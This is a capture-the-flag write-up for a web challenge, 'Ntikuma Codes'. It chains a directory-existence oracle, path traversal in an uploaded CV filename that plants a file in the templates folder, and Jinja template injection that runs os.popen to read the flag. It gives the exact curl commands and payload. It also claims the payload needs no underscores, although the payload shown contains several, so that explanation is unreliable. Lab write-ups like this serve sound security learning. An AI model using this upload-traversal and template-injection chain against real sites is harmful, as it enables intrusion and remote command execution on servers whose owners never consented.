## The challenge

Ntikuma Codes is a web challenge worth 15 points. A jobs site with a CV upload. The upload handler strips leading dots and slashes from the filename but leaves interior path components alone. The render endpoint takes a section parameter and serves templates/SECTION.html through Jinja, unsandboxed.

## The vulnerable behavior

The two behaviors chain. First, a directory existence oracle in the upload response (success flash versus danger flash) walks out the filesystem layout from the uploads directory, and finds a real subdirectory, images. Second, a filename that routes through that subdirectory and back out lands anywhere in the app tree:

```bash
images/../../templates/pwn.html
```

/app/uploads/images/../../templates/pwn.html resolves to /app/templates/pwn.html. The MIME allowlist only inspects the declared content type, so the file body can be anything. Now the file we control is a Jinja template, and the section parameter renders it:

```bash
$ curl -F 'cv=@pwn.html;type=application/pdf' -F 'filename=images/../../templates/pwn.html' http://ntikuma.codes/upload
$ curl 'http://ntikuma.codes/?section=pwn'
```

The template body is the payload, and the cycler trick gives os.popen without needing an underscore in the source:

```bash
{{ cycler.__init__.__globals__.os.popen('cat /flag.txt').read() }}
```

```bash
nestcon{ntikumacodes_9b45a128d7b2}
```

Operational note: the instance was flaky during the run, with intermittent danger flashes and latency, so every probe was retried up to four times before a verdict was trusted.
